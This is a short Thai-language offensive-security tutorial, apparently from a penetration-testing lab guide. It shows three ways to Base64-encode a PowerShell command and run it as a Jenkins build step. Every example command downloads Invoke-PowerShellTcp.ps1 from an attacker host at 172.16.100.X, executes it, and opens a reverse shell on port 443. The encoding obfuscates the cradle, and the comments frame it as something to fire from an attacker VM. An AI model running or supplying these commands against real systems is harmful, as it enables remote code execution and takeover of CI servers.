#### **วิธีที่ 1: Encode command สั้นๆ ตรงๆ**

เหมาะกับ command ง่ายๆ เช่น whoami หรือ download-execute cradle

```powershell
# พิมพ์บน Attacker VM ก่อนเลย
$cmd = 'iex (iwr http://172.16.100.X/Invoke-PowerShellTcp.ps1 -UseBasicParsing);Power -Reverse -IPAddress 172.16.100.X -Port 443'

# แปลงเป็น Unicode bytes แล้ว encode เป็น Base64
$bytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$enc = [Convert]::ToBase64String($bytes)

# ดูผลที่ได้
Write-Host $enc
```

นำ output ที่ได้ไปใส่ใน Jenkins Build Step แบบนี้:

```powershell
powershell -EncodedCommand <BASE64_OUTPUT_ที่ได้>
```

---

#### **วิธีที่ 2: Encode แบบ one-liner เดียวจบ (ท่า Copy-Paste)**

```powershell
# ทำทุกอย่างในบรรทัดเดียว แล้วได้ command พร้อมใช้เลย
powershell -EncodedCommand ([Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('iex (iwr http://172.16.100.X/Invoke-PowerShellTcp.ps1 -UseBasicParsing);Power -Reverse -IPAddress 172.16.100.X -Port 443')))
```

---

#### **วิธีที่ 3: Decode กลับมาตรวจสอบว่าถูกต้องไหม (ท่า Verify)**

```powershell
# เอา Base64 string มา decode กลับดู ก่อนยิงจริง
$enc = "BASE64_STRING_ที่ได้มา"
[System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($enc))
```PowerShell Encoded Command (Base64 Encoding)